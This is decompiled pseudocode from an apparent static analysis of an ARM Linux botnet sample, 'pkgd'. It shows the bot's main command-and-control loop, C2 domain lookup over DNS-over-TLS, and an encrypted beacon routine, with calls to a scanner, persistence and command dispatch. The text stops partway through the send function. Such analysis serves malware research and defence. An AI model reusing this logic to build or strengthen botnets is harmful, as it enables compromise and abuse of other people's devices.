/* pkgd (STD000 v5) ARMv7l - Ciclo principale, DNS-over-TLS, invio e ricezione.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== main_c2_loop  @0x000106f0 ==== */
void main_c2_loop(undefined4 param_1)

{
  longlong lVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  int *piVar10;
  undefined4 uVar11;
  char *pcVar12;
  undefined4 *puVar13;
  int iVar14;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  undefined4 extraout_r1_01;
  undefined4 extraout_r1_02;
  undefined4 extraout_r1_03;
  undefined4 extraout_r1_04;
  undefined4 extraout_r1_05;
  char *pcVar15;
  uint extraout_r1_06;
  undefined4 extraout_r2;
  char cVar16;
  uint uVar17;
  char *pcVar18;
  undefined4 uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  char *pcVar23;
  bool bVar24;
  undefined8 uVar25;
  undefined8 uVar26;
  longlong lVar27;
  undefined8 uVar28;
  int local_8c70;
  uint local_8c6c;
  int local_8c68;
  uint local_8c5c;
  undefined4 local_8c3c;
  undefined4 local_8c38;
  undefined4 local_8c34;
  undefined4 local_8c30;
  undefined4 uStack_8c2c;
  undefined4 local_8c28;
  undefined4 uStack_8c24;
  undefined2 local_8c20;
  undefined2 uStack_8c1e;
  int local_8c1c [3];
  char local_8c10 [32];
  undefined1 auStack_8bf0 [64];
  undefined1 auStack_8bb0 [64];
  uint local_8b70;
  uint local_8b6c;
  uint local_8b68;
  int local_8b64;
  uint auStack_8b0c [32];
  undefined1 auStack_8a8c [256];
  undefined1 auStack_898c [300];
  undefined4 local_8860;
  undefined4 local_885c;
  uint local_4860 [7];
  undefined1 auStack_4842 [18406];
  
  FUN_000455b4();
  FUN_000455b8();
  FUN_000575e0();
  uVar25 = FUN_0004fa9c(param_1);
  uVar21 = DAT_00010c08;
  iVar8 = DAT_00010c04;
  iVar6 = DAT_00010c00;
  iVar14 = DAT_00010bfc;
  iVar9 = (int)((ulonglong)uVar25 >> 0x20);
  pbVar5 = (byte *)(DAT_00010bf0 + 0x10723);
  pcVar12 = (char *)(DAT_00010bf4 + 0x1072f);
  uVar22 = DAT_00010bf8;
  do {
    uVar17 = iVar14 * (uVar22 + iVar6 + (uVar22 + iVar6 >> 0xd));
    pbVar5 = pbVar5 + 1;
    uVar17 = uVar17 + (uVar17 >> 0x11) & 7;
    uVar20 = iVar14 * (uVar22 + (uVar22 >> 0xd));
    uVar22 = uVar22 + iVar8;
    pcVar12 = pcVar12 + 1;
    *pcVar12 = (*pbVar5 << (8 - uVar17 & 0xff) | *pbVar5 >> uVar17) -
               ((char)uVar20 + (char)(uVar20 >> 0x11));
    iVar4 = DAT_00010c14;
    iVar3 = DAT_00010c0c;
  } while (uVar22 != uVar21);
  pcVar12 = (char *)(DAT_00010c0c + 0x107ac);
  puVar13 = (undefined4 *)(DAT_00010c10 + 0x107b8);
  *(undefined1 *)(DAT_00010c0c + 0x10983) = 0;
  *puVar13 = pcVar12;
  iVar14 = 1;
  do {
    pcVar18 = pcVar12 + 1;
    bVar24 = iVar14 == 0x19;
    if (iVar14 < 0x1a) {
      bVar24 = *pcVar12 == '\0';
    }
    if (bVar24) {
      *(char **)(iVar4 + 0x107d4 + iVar14 * 4) = pcVar18;
      iVar14 = iVar14 + 1;
    }
    pcVar12 = pcVar18;
  } while ((char *)(iVar3 + 0x10983) != pcVar18);
  FUN_0004ac50(2,1);
  FUN_0004ac50(1);
  FUN_0004ac50(0xd,1);
  FUN_0004ac50(3,1);
  FUN_0004ac50(0x14,1);
  FUN_0004ac50(0x15,1);
  FUN_0004ac50(10,1);
  FUN_0004ac50(0xc,1);
  FUN_0004ac50(0xe,1);
  FUN_0004ac50(5,1);
  FUN_0004ac50(0x18,1);
  FUN_0004ac50(0x19,1);
  FUN_0004ac50(0x1a,1);
  FUN_0004ac50(0x1b,1);
  FUN_0004ac50(0x1d,1);
  FUN_0004ac50(0x1e,1);
  FUN_0004ac50(0x1c,1);
  FUN_0004ac50(0xf,1);
  iVar14 = DAT_00010c18;
  FUN_0004ac50(0x11,DAT_00010c1c + 0x108d8);
  iVar6 = open(*(undefined4 *)(iVar14 + 0x108ec),1);
  if (iVar6 == -1) {
    iVar14 = open(*(undefined4 *)(iVar14 + 0x108f0),1);
    if (iVar14 != -1) {
      write(iVar14,DAT_00010c60 + 0x10bd8,3);
      close(iVar14);
    }
  }
  else {
    write(iVar6,DAT_00010c20 + 0x10904,5);
    close(iVar6);
  }
  FUN_0004f400(0,0);
  iVar14 = DAT_00010c2c;
  uVar21 = DAT_00010be8;
  local_8860 = DAT_00010c24;
  local_4860[3] = 0;
  local_4860[4] = 0;
  local_4860[5] = 0;
  local_4860[2] = DAT_00010c28;
  local_4860[0] = DAT_00010be8;
  local_4860[1] = DAT_00010bec;
  local_885c = 0;
  FUN_00047c3c(0xb9);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109cc),DAT_00010c30 + 0x10994);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109d0),DAT_00010c34 + 0x109a4);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109d4),DAT_00010c38 + 0x109b4);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109d8),DAT_00010c3c + 0x109c4);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109dc),DAT_00010c40 + 0x109d4);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109e0),DAT_00010c44 + 0x109e4);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109e4),DAT_00010c48 + 0x109f4);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109e8),DAT_00010c4c + 0x10a04);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109ec),DAT_00010c50 + 0x10a14);
  FUN_0002125c(*(undefined4 *)(iVar14 + 0x109f0),DAT_00010c54 + 0x10a24);
  FUN_000210c0(7,extraout_r1,0x40000000,0);
  FUN_000210c0(6,extraout_r1_00,0x40000000,0);
  FUN_000210c0(0xb,extraout_r1_01,0x40000000,0);
  FUN_000210c0(3,extraout_r1_02,0x800000,0);
  FUN_000210c0(0xc,extraout_r1_03,0x800000,0);
  FUN_000210c0(0xd,extraout_r1_04,0x28,0);
  FUN_000210c0(0xe,extraout_r1_05,99,0);
  FUN_000211b8(0);
  FUN_000211b8(1);
  FUN_000211b8(9);
  FUN_000211b8(2);
  FUN_000211b8(8);
  FUN_000211b8(0xf);
  local_4860[0] = 0;
  local_4860[1] = 0;
  local_4860[2] = 0;
  local_4860[3] = 0;
  FUN_00047b90(4,local_4860);
  FUN_00047b50(0,0,0xffffffec);
  uVar22 = time(0);
  iVar14 = FUN_0004f2a4();
  FUN_0004a6f4(uVar22 ^ iVar14 << 0x10);
  iVar14 = FUN_00047a88(2);
  if (iVar14 != -1) {
    FUN_00047ac4();
    FUN_00047acc(iVar14);
    iVar14 = FUN_00047af0(iVar14,local_4860,0x40);
    if ((iVar14 == 0) && (iVar14 = open(local_4860,2), iVar14 != -1)) {
      FUN_000479a4(iVar14,DAT_00010c94,0);
    }
  }
  FUN_0004f414();
  FUN_00031888(auStack_8bf0,*(undefined4 *)(DAT_00010c58 + 0x10b7c),0x40);
  if ((((int)uVar25 < 2) || (*(char **)(iVar9 + 4) == (char *)0x0)) ||
     (**(char **)(iVar9 + 4) == '\0')) {
    FUN_0004bae4(DAT_00010c5c + 0x10b9c);
    (*(code *)0x1070c)(1);
    return;
  }
  FUN_00031888();
  uVar19 = *(undefined4 *)(iVar9 + 4);
  uVar7 = strlen(uVar19);
  memset(uVar19,0,uVar7);
  FUN_0004bae4(DAT_00010c64 + 0x10d04);
  FUN_0004bae4(DAT_00010c68 + 0x10d10);
  FUN_0004bae4(DAT_00010c6c + 0x10d1c);
  FUN_0001fb58((int)uVar25,iVar9);
  local_8c1c[0] = 0;
  local_8c1c[1] = 0;
  local_8c1c[2] = 0;
  local_8c20 = 2;
  uStack_8c1e = htons(DAT_00010c70);
  iVar14 = decrypt_c2_domain(DAT_00010c74 + 0x10d6c,0x28,auStack_8a8c,0x100);
  if (iVar14 == 0) {
    resolve_over_tls(auStack_8a8c,local_8c1c);
  }
  iVar6 = FUN_0004f294();
  iVar8 = sysconf(0x55);
  uVar25 = sysconf(0x1e);
  iVar14 = iVar8;
  if (0 < iVar8) {
    iVar14 = (int)uVar25;
  }
  uVar7 = extraout_r2;
  if (0 < iVar14) {
    uVar7 = 0;
  }
  lVar1 = CONCAT44((int)((ulonglong)uVar25 >> 0x20),uVar7);
  if (0 < iVar14) {
    lVar1 = (longlong)iVar8 * (longlong)(int)uVar25;
  }
  if (iVar14 < 1) {
    local_8c6c = 0;
  }
  else {
    local_8c6c = (uint)lVar1 >> 0x14 | (int)((ulonglong)lVar1 >> 0x20) << 0xc;
  }
  uVar22 = sysconf(0x54);
  if (0 < (int)uVar22) {
    uVar21 = uVar22;
  }
  if ((int)uVar22 < 1) {
    uVar21 = 1;
  }
  iVar14 = FUN_0004b1a8(*(undefined4 *)(DAT_00010c78 + 0x10df4),&local_8b70);
  if (iVar14 == 0) {
    uVar22 = 0;
    if (local_8b68 != 0 || local_8b64 != 0) {
      if (local_8b6c == 0) {
        local_8b6c = local_8b70;
      }
      uVar22 = (uint)((ulonglong)local_8b68 * (ulonglong)local_8b6c) >> 0x14 |
               (local_8b6c * local_8b64 +
               (int)((ulonglong)local_8b68 * (ulonglong)local_8b6c >> 0x20)) * 0x1000;
    }
  }
  else {
    uVar22 = 0;
  }
  FUN_00031888(auStack_8bb0);
  local_8c10[0] = '\0';
  iVar8 = FUN_0004b788(*(undefined4 *)(DAT_00010c7c + 0x10e44),DAT_00010c80 + 0x10e2c);
  iVar14 = DAT_00010c84;
  do {
    if (iVar8 == 0) goto LAB_00010f3c;
    iVar9 = FUN_0004b620(local_4860,0x100,iVar8);
    if (iVar9 == 0) goto LAB_00010f34;
    iVar9 = FUN_0004ca38(local_4860,*(undefined4 *)(iVar14 + 0x10e68),10);
  } while ((((iVar9 != 0) &&
            (iVar9 = FUN_0004ca38(local_4860,*(undefined4 *)(iVar14 + 0x10e6c),9), iVar9 != 0)) &&
           ((iVar9 = FUN_0004ca38(local_4860,*(undefined4 *)(iVar14 + 0x10e70),9), iVar9 != 0 &&
            (iVar9 = FUN_0004ca38(local_4860,*(undefined4 *)(iVar14 + 0x10e74),8), iVar9 != 0)))) ||
          (iVar9 = strchr(local_4860,0x3a), iVar9 == 0));
  pcVar12 = (char *)(iVar9 + 1);
  if (*(char *)(iVar9 + 1) == ' ' || *(char *)(iVar9 + 1) == '\t') {
    do {
      pcVar12 = pcVar12 + 1;
    } while (*pcVar12 == '\t' || *pcVar12 == ' ');
  }
  cVar16 = *pcVar12;
  if (cVar16 == '\n' || cVar16 == '\0') {
    pcVar23 = (char *)0x0;
  }
  else {
    pcVar15 = pcVar12 + 0x1f;
    iVar14 = 1 - (int)pcVar12;
    pcVar18 = local_8c10;
    do {
      if (cVar16 == ' ') {
        cVar16 = '_';
      }
      pcVar23 = pcVar12 + iVar14;
      *pcVar18 = cVar16;
      pcVar12 = pcVar12 + 1;
      cVar16 = *pcVar12;
      if (cVar16 == '\0' || cVar16 == '\n') goto LAB_00010f28;
      pcVar18 = pcVar18 + 1;
    } while (pcVar12 != pcVar15);
    pcVar23 = (char *)0x1f;
  }
LAB_00010f28:
  local_8c10[(int)pcVar23] = '\0';
LAB_00010f34:
  FUN_0004b3f0(iVar8);
LAB_00010f3c:
  if (local_8c10[0] == '\0') {
    snprintf(local_8c10,0x20,DAT_00010cbc + 0x115c8,*(undefined4 *)(DAT_00010cb8 + 0x115fc));
  }
  snprintf(auStack_898c,300,DAT_00010c88 + 0x10f70,DAT_00010c8c + 0x10f74,auStack_8bb0,
               iVar6 == 0,local_8c6c,uVar22,uVar21,local_8c10);
  uVar7 = strlen(auStack_898c);
  iVar14 = DAT_00010c90 + 0x10fa4;
  iVar6 = 0;
  uVar25 = 0;
  bVar2 = false;
  bVar24 = false;
  do {
    while( true ) {
      local_8c70 = (int)((ulonglong)uVar25 >> 0x20);
      if (((local_8c1c[0] == 0) ||
          (uVar26 = time(0),
          (int)(uint)((uint)uVar26 - (uint)uVar25 < 0x3c) <=
          (int)((int)((ulonglong)uVar26 >> 0x20) -
               (local_8c70 + (uint)((uint)uVar26 < (uint)uVar25))))) &&
         (iVar8 = resolve_over_tls(auStack_8a8c,local_8c1c), iVar8 == 0)) {
        uVar25 = time();
      }
      if ((local_8c1c[0] != 0) && (uVar21 = socket(2,1,0), uVar21 != 0xffffffff)) break;
      if ((DAT_00010c98 <= iVar6) || (iVar6 = iVar6 + 1, DAT_00010ca0 < iVar6)) {
        restart_self();
      }
LAB_00010fe4:
      sleep(1);
    }
    local_8c3c = 1;
    setsockopt(uVar21,6,1,&local_8c3c,4);
    local_8c38 = 1;
    setsockopt(uVar21,1,9,&local_8c38,4);
    iVar8 = FUN_00021298(uVar21,&local_8c20,0x10,5);
    if (iVar8 != 0) {
LAB_00011180:
      close(uVar21);
      if ((DAT_00010c98 <= iVar6) || (iVar6 = iVar6 + 1, DAT_00010ca0 < iVar6)) {
        restart_self();
      }
      if ((uint)(iVar6 * -0x11111111) <= DAT_00010c9c) {
        local_8c1c[0] = 0;
        uVar25 = 0;
      }
      goto LAB_00010fe4;
    }
    uVar22 = FUN_0004f2d8();
    if (DAT_00010ca4 < uVar22) {
      uVar19 = FUN_0004f2d8();
      FUN_00043b60(uVar19,DAT_00010cb0);
      if (DAT_00010cb4 < extraout_r1_06) goto LAB_000111f4;
    }
    else {
LAB_000111f4:
      if (!bVar24) {
        sleep(3);
        start_scanner();
        bVar24 = true;
      }
    }
    iVar8 = c2_send(uVar21,auStack_898c,uVar7);
    if (iVar8 != 0) goto LAB_00011180;
    if (!bVar2) {
      watchdog_and_persistence(auStack_8bf0);
    }
    uVar22 = 1 << (uVar21 & 0x1f);
    iVar6 = 0;
    local_8c5c = 0;
    lVar1 = 0;
LAB_00011254:
    do {
      local_8c68 = (int)((ulonglong)lVar1 >> 0x20);
      FUN_00032bc0();
      lVar27 = time(0);
      iVar8 = FUN_00032d0c();
      if (iVar8 == 0) {
        if (lVar1 != 0) {
          memcpy((int)&local_8860 + 1,iVar14,6);
          c2_send(uVar21,&local_8860,6);
          lVar1 = 0;
        }
      }
      else if ((int)(uint)((uint)lVar27 - (uint)lVar1 < 10) <=
               (int)((int)((ulonglong)lVar27 >> 0x20) -
                    (local_8c68 + (uint)((uint)lVar27 < (uint)lVar1)))) {
        uVar26 = FUN_00032d80();
        uVar28 = thunk_FUN_00038f0c();
        uVar19 = FUN_00032d44();
        uVar11 = thunk_FUN_00038f24();
        iVar8 = snprintf(auStack_8b0c,0x80,DAT_00010cac + 0x1144c,uVar19,uVar26,uVar28,uVar19,
                             uVar11);
        memcpy((int)&local_8860 + 1,auStack_8b0c,iVar8);
        iVar8 = c2_send(uVar21,&local_8860,iVar8 + 1);
        lVar1 = lVar27;
        if (iVar8 != 0) break;
      }
      local_8c30 = 10;
      uStack_8c2c = 0;
      local_8c28 = 0;
      uStack_8c24 = 0;
      memset(auStack_8b0c,0,0x80);
      auStack_8b0c[uVar21 >> 5] = uVar22;
      time(0);
      iVar8 = FUN_0004aa14(uVar21 + 1,auStack_8b0c,0,0,&local_8c30);
      if (iVar8 < 0) {
        piVar10 = (int *)FUN_00045598();
        if (*piVar10 != 4) break;
        goto LAB_00011254;
      }
      if (iVar8 != 0) {
        if ((uVar22 & auStack_8b0c[uVar21 >> 5]) != 0) {
          if (DAT_00010ca8 < local_8c5c) {
            iVar6 = 0;
            local_8c5c = 0;
          }
          else {
            iVar6 = FUN_00049a20(uVar21,(int)local_4860 + local_8c5c,0x47ff - local_8c5c,0x4000);
            if (iVar6 == 0) break;
            if (iVar6 < 0) {
              piVar10 = (int *)FUN_00045598();
              if (*piVar10 != 0xb && *piVar10 != 4) break;
              iVar6 = 0;
            }
            else {
              local_8c5c = local_8c5c + iVar6;
              *(undefined1 *)((int)local_4860 + local_8c5c) = 0;
              do {
                if ((local_8c5c < 0x1e) ||
                   (uVar17 = (local_4860[0] >> 8 & 0xff | (local_4860[0] & 0xff) << 8) + 0x1e,
                   local_8c5c < uVar17)) {
LAB_00011594:
                  iVar6 = 0;
                  goto LAB_00011254;
                }
                local_8c34 = 0x4000;
                iVar6 = c2_decrypt_packet(local_4860,uVar17,&local_8860,&local_8c34);
                if (iVar6 == 0) {
                  dispatch_command(&local_8860,local_8c34,uVar21);
                }
                if (local_8c5c <= uVar17) {
                  local_8c5c = 0;
                  goto LAB_00011594;
                }
                local_8c5c = local_8c5c - uVar17;
                FUN_0004c398(local_4860,(int)local_4860 + uVar17,local_8c5c);
                *(undefined1 *)((int)local_4860 + local_8c5c) = 0;
              } while (local_8c5c != 0);
              iVar6 = 0;
            }
          }
        }
        goto LAB_00011254;
      }
      iVar8 = c2_send(uVar21,&local_8860);
      if (iVar8 != 0) break;
      iVar8 = FUN_0001e484();
      iVar6 = iVar6 + 1;
      if (iVar8 == 0) {
        if (6 < iVar6) break;
        goto LAB_00011254;
      }
    } while (iVar6 < 0x1f);
    close(uVar21);
    iVar6 = 0;
    bVar2 = true;
  } while( true );
}

/* ==== resolve_over_tls  @0x0001fd40 ==== */
undefined4 resolve_over_tls(char *param_1,int param_2)

{
  uint uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  byte *pbVar6;
  uint uVar7;
  uint uVar8;
  int *piVar9;
  undefined4 uVar10;
  int iVar11;
  int iVar12;
  uint *puVar13;
  undefined1 *puVar14;
  int iVar15;
  int iVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int *piVar20;
  int iVar21;
  undefined1 local_14f0;
  int local_14e4;
  undefined1 auStack_14d4 [4];
  undefined8 uStack_14d0;
  undefined8 local_14c8;
  undefined4 local_14bc;
  undefined4 local_14b8;
  undefined4 local_14b4;
  undefined4 local_14b0;
  uint auStack_14ac [32];
  undefined2 local_142c;
  undefined1 local_142a;
  undefined1 local_1427;
  undefined1 local_122c;
  undefined1 local_122b;
  undefined1 auStack_122a [514];
  byte local_1028 [8];
  ushort local_1020;
  byte abStack_101e [4090];
  
  iVar3 = FUN_00048634(2,param_1,auStack_14d4);
  if (iVar3 == 1) {
    if (param_2 != 0) {
      memcpy(param_2,auStack_14d4,4);
      return 0;
    }
    return 0;
  }
  memset(&local_142c,0,0x200);
  local_142a = 1;
  local_1427 = 1;
  local_142c = (undefined2)DAT_00020490;
  if (*param_1 == '\0') {
    iVar16 = 0xc;
    iVar11 = 0x10;
    iVar4 = 0xf;
    iVar3 = 0xe;
    iVar19 = 0xd;
    local_14e4 = 0x11;
    local_14f0 = 0;
  }
  else {
    iVar16 = 0xc;
    iVar19 = 0xd;
    do {
      while( true ) {
        iVar3 = strchr(param_1,0x2e);
        puVar14 = (undefined1 *)((int)&local_142c + iVar16);
        iVar11 = iVar3 - (int)param_1;
        iVar4 = (int)&local_142c + iVar19;
        if (iVar3 == 0) {
          iVar3 = strlen(param_1);
          if (iVar3 - 1U < 0x3f) {
            iVar16 = iVar3 + iVar19;
            *puVar14 = (char)iVar3;
            memcpy(iVar4,param_1,iVar3);
            local_14e4 = iVar16 + 5;
            local_14f0 = (undefined1)((uint)local_14e4 >> 8);
            iVar19 = iVar16 + 1;
            iVar3 = iVar16 + 2;
            iVar4 = iVar16 + 3;
            iVar11 = iVar16 + 4;
          }
          else {
            local_14e4 = iVar16 + 5;
            local_14f0 = (undefined1)((uint)local_14e4 >> 8);
            iVar3 = iVar16 + 2;
            iVar4 = iVar16 + 3;
            iVar11 = iVar16 + 4;
          }
          goto LAB_0001fe6c;
        }
        if (iVar11 - 1U < 0x3f) break;
        param_1 = (char *)(iVar3 + 1);
        if (*(char *)(iVar3 + 1) == '\0') goto LAB_00020300;
      }
      *puVar14 = (char)iVar11;
      iVar16 = iVar11 + iVar19;
      memcpy(iVar4,param_1);
      param_1 = (char *)(iVar3 + 1);
      iVar19 = iVar16 + 1;
    } while (*(char *)(iVar3 + 1) != '\0');
LAB_00020300:
    local_14e4 = iVar16 + 5;
    local_14f0 = (undefined1)((uint)local_14e4 >> 8);
    iVar3 = iVar16 + 2;
    iVar4 = iVar16 + 3;
    iVar11 = iVar16 + 4;
  }
LAB_0001fe6c:
  piVar20 = (int *)(DAT_00020494 + 0x1fe7c);
  *(undefined1 *)((int)&local_142c + iVar16) = 0;
  iVar21 = DAT_00020498 + 0x1fe8c;
  *(undefined1 *)((int)&local_142c + iVar19) = 0;
  *(undefined1 *)((int)&local_142c + iVar3) = 1;
  *(undefined1 *)((int)&local_142c + iVar4) = 0;
  *(undefined1 *)((int)&local_142c + iVar11) = 1;
  iVar3 = 0;
LAB_0001feb0:
  while( true ) {
    uVar17 = iVar3 + *piVar20;
    uVar18 = uVar17 & 3;
    if ((int)uVar17 < 1) {
      uVar18 = -(-uVar17 & 3);
    }
    if ((*(char *)(iVar21 + uVar18) == '\0' || iVar3 == 3) &&
       (uVar17 = socket(2,1,0), -1 < (int)uVar17)) break;
LAB_000201e4:
    iVar3 = iVar3 + 1;
    if (iVar3 == 4) {
      return 0xffffffff;
    }
  }
  local_14b8 = 0;
  local_14b4 = 0;
  local_14b0 = 0;
  local_14bc = 2;
  uVar2 = htons(DAT_0002049c);
  local_14bc = CONCAT22(uVar2,(undefined2)local_14bc);
  iVar4 = FUN_00048634(2,*(undefined4 *)(DAT_000204a0 + 0x1ff3c + uVar18 * 4),&local_14b8);
  if (iVar4 != 1) {
    *(undefined1 *)(iVar21 + uVar18) = 1;
    close(uVar17);
    goto LAB_000201e4;
  }
  uVar5 = FUN_000455fc(uVar17,3,0);
  FUN_000455fc(uVar17,4,uVar5 | 0x800);
  iVar4 = FUN_00047db4(uVar17,&local_14bc,0x10);
  if (-1 < iVar4) {
LAB_0001ff94:
    FUN_000455fc(uVar17,4,uVar5);
    iVar4 = FUN_0003178c(uVar17,0);
    if (iVar4 == 0) {
      *(undefined1 *)(DAT_000204a8 + 0x203bc + uVar18) = 1;
      close(uVar17);
      goto LAB_000201e4;
    }
    local_122c = local_14f0;
    local_122b = (undefined1)local_14e4;
    memcpy(auStack_122a,&local_142c);
    iVar11 = FUN_00031828(iVar4,&local_122c,iVar16 + 7);
    if (-1 < iVar11) {
      iVar11 = 0;
      while (iVar19 = FUN_00031838(iVar4,local_1028 + iVar11,0x1000 - iVar11), 0 < iVar19) {
        iVar11 = iVar11 + iVar19;
        if (0 < iVar11 + -3) {
          pbVar6 = local_1028;
          iVar19 = 0;
          do {
            iVar15 = iVar19 + 2;
            iVar12 = iVar19 + 1;
            if ((pbVar6[2] == 0x12) && (pbVar6[3] == 0x34)) {
              uVar5 = (uint)CONCAT11(*pbVar6,pbVar6[1]);
              if ((uVar5 != 0) && ((int)(uVar5 + iVar15) <= iVar11)) {
                if ((uVar5 < 0xc) ||
                   (uVar1 = (uint)(*(ushort *)(local_1028 + iVar19 + 8) >> 8) |
                            (*(ushort *)(local_1028 + iVar19 + 8) & 0xff) << 8, uVar1 == 0))
                goto LAB_000202b0;
                if (uVar5 != 0xc) {
                  iVar19 = 0xc;
                  goto LAB_000200d4;
                }
                iVar11 = 0x10;
                goto LAB_000200f4;
              }
            }
            pbVar6 = pbVar6 + 1;
            iVar19 = iVar12;
          } while (iVar11 + -3 != iVar12);
        }
        if (0xfff < iVar11) break;
      }
    }
    goto LAB_000202b0;
  }
  piVar9 = (int *)FUN_00045598();
  if (*piVar9 == 0x73) {
    uStack_14d0 = DAT_00020480;
    local_14c8 = DAT_00020488;
    uVar10 = memset(auStack_14ac,0,0x80);
    auStack_14ac[uVar17 >> 5] = 1 << (uVar17 & 0x1f);
    iVar4 = FUN_0004aa14(uVar17 + 1,0,uVar10,0,&uStack_14d0);
    if ((iVar4 < 1) || ((auStack_14ac[uVar17 >> 5] >> (uVar17 & 0x1f) & 1) == 0)) {
      *(undefined1 *)(DAT_000204a4 + 0x202a0 + uVar18) = 1;
      close(uVar17);
      goto LAB_000201e4;
    }
    goto LAB_0001ff94;
  }
  goto LAB_000202b8;
  while( true ) {
    if ((uVar7 & 0xc0) == 0xc0) {
      iVar11 = iVar19 + 2;
      if ((iVar11 < (int)uVar5) && (local_1028[iVar11 + iVar15] == 0)) goto LAB_000200f0;
      iVar11 = iVar19 + 6;
      goto LAB_000200f4;
    }
    iVar19 = iVar19 + uVar7 + 1;
    if ((int)uVar5 <= iVar19) break;
LAB_000200d4:
    uVar7 = (uint)local_1028[iVar19 + iVar15];
    if (uVar7 == 0) {
      iVar11 = iVar19;
      if (iVar19 < (int)uVar5) {
LAB_000200f0:
        iVar11 = iVar11 + 5;
        goto LAB_000200f4;
      }
      break;
    }
  }
  iVar11 = iVar19 + 4;
LAB_000200f4:
  uVar7 = 0;
  do {
    iVar19 = iVar11 + 10;
    if ((int)uVar5 <= iVar19) break;
    uVar8 = (uint)local_1028[iVar11 + iVar15];
    if ((uVar8 & 0xc0) == 0xc0) {
      iVar19 = iVar11 + 0xc;
      iVar11 = iVar11 + 2;
    }
    else if (iVar11 < (int)uVar5) {
      while( true ) {
        if (uVar8 == 0) break;
        if ((uVar8 & 0xc0) == 0xc0) {
          iVar12 = iVar11 + 2;
          if ((iVar12 < (int)uVar5) && (local_1028[iVar12 + iVar15] == 0)) goto LAB_000201c4;
          iVar19 = iVar11 + 0xc;
          iVar11 = iVar12;
          goto LAB_00020100;
        }
        iVar11 = iVar11 + uVar8 + 1;
        if ((int)uVar5 <= iVar11) goto LAB_00020380;
        uVar8 = (uint)local_1028[iVar11 + iVar15];
      }
      iVar12 = iVar11;
      if (iVar11 < (int)uVar5) {
LAB_000201c4:
        iVar19 = iVar12 + 0xb;
        iVar11 = iVar12 + 1;
      }
      else {
LAB_00020380:
        iVar19 = iVar11 + 10;
      }
    }
LAB_00020100:
    if ((int)uVar5 < iVar19) break;
    iVar12 = iVar11 + iVar15;
    uVar8 = (uint)CONCAT11(local_1028[iVar12 + 8],local_1028[iVar12 + 9]);
    if (CONCAT11(local_1028[iVar11 + iVar15],local_1028[iVar12 + 1]) == 1 &&
        (CONCAT11(local_1028[iVar12 + 2],local_1028[iVar12 + 3]) == 1 && uVar8 == 4)) {
      if (iVar11 + 0xe <= (int)uVar5) {
        memcpy(param_2,local_1028 + iVar11 + 10 + iVar15,4);
        puVar13 = (uint *)(DAT_000204b0 + 0x20454);
        *(undefined1 *)(DAT_000204ac + 0x2044c + uVar18) = 0;
        *puVar13 = uVar18;
        FUN_0003187c(iVar4);
        close(uVar17);
        return 0;
      }
      break;
    }
    uVar7 = uVar7 + 1;
    iVar11 = uVar8 + iVar19;
  } while (uVar1 != uVar7);
LAB_000202b0:
  FUN_0003187c(iVar4);
LAB_000202b8:
  iVar3 = iVar3 + 1;
  close(uVar17);
  if (iVar3 == 4) {
    return 0xffffffff;
  }
  goto LAB_0001feb0;
}

/* ==== c2_send  @0x0001c9d0 ==== */
undefined4 c2_send(undefined4 param_1,undefined4 param_2,uint param_3)

{
  ushort *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  uint local_54;
  uint local_50;
  uint local_4c;
  undefined1 auStack_48 [36];
  
  if (0xffff < param_3) {
    return 0xffffffff;
  }
  uVar9 = param_3 + 0x1e;
  puVar1 = (ushort *)thunk_FUN_000472c4(uVar9);
  if (puVar1 == (ushort *)0x0) {
    return 0xffffffff;
  }
  build_key(auStack_48);
  iVar2 = open(DAT_0001cc48 + 0x1ca1c,0);
  if (-1 < iVar2) {
    iVar3 = read(iVar2,&local_54,0xc);
    close(iVar2);
    if (iVar3 == 0xc) goto LAB_0001cb64;
  }
  uVar4 = time(0);
  iVar2 = FUN_0004f2a4();
  iVar2 = DAT_0001cc4c * (uVar4 ^ (uint)&local_54 ^ iVar2 << 8) + 0x3039;
  uVar6 = DAT_0001cc4c * iVar2 + 0x3039;
  uVar7 = DAT_0001cc4c * uVar6 + 0x3039;
  uVar4 = DAT_0001cc4c * uVar7 + 0x3039;
  local_54 = uVar7 & 0xff0000 | uVar6 >> 8 & 0xff00 | (uint)(iVar2 * 0x100) >> 0x18 |
             (uVar4 >> 0x10) << 0x18;
  iVar2 = DAT_0001cc4c * uVar4 + 0x3039;
  uVar6 = DAT_0001cc4c * iVar2 + 0x3039;
  uVar7 = DAT_0001cc4c * uVar6 + 0x3039;
  uVar4 = DAT_0001cc4c * uVar7 + 0x3039;
  local_50 = uVar7 & 0xff0000 | uVar6 >> 8 & 0xff00 | (uint)(iVar2 * 0x100) >> 0x18 |
             (uVar4 >> 0x10) << 0x18;
  iVar2 = DAT_0001cc4c * uVar4 + 0x3039;
  uVar4 = DAT_0001cc4c * iVar2 + 0x3039;
  uVar6 = DAT_0001cc4c * uVar4 + 0x3039;
  local_4c = uVar6 & 0xff0000 | uVar4 >> 8 & 0xff00 | (uint)(iVar2 * 0x100) >> 0x18 |
             (uVar6 * DAT_0001cc4c + 0x3039 >> 0x10) << 0x18;
LAB_0001cb64:
  *puVar1 = (ushort)(byte)(param_3 >> 8) | (ushort)(param_3 << 8);
  memcpy(puVar1 + 1,&local_54,0xc);
  chacha_variant_xor(auStack_48,&local_54,param_2,puVar1 + 7,param_3);
  mac_tag(auStack_48,&local_54,puVar1 + 7,param_3,(int)puVar1 + param_3 + 0xe);
  uVar8 = DAT_0001cc50;
  if (uVar9 != 0) {
    uVar4 = 0;
    do {
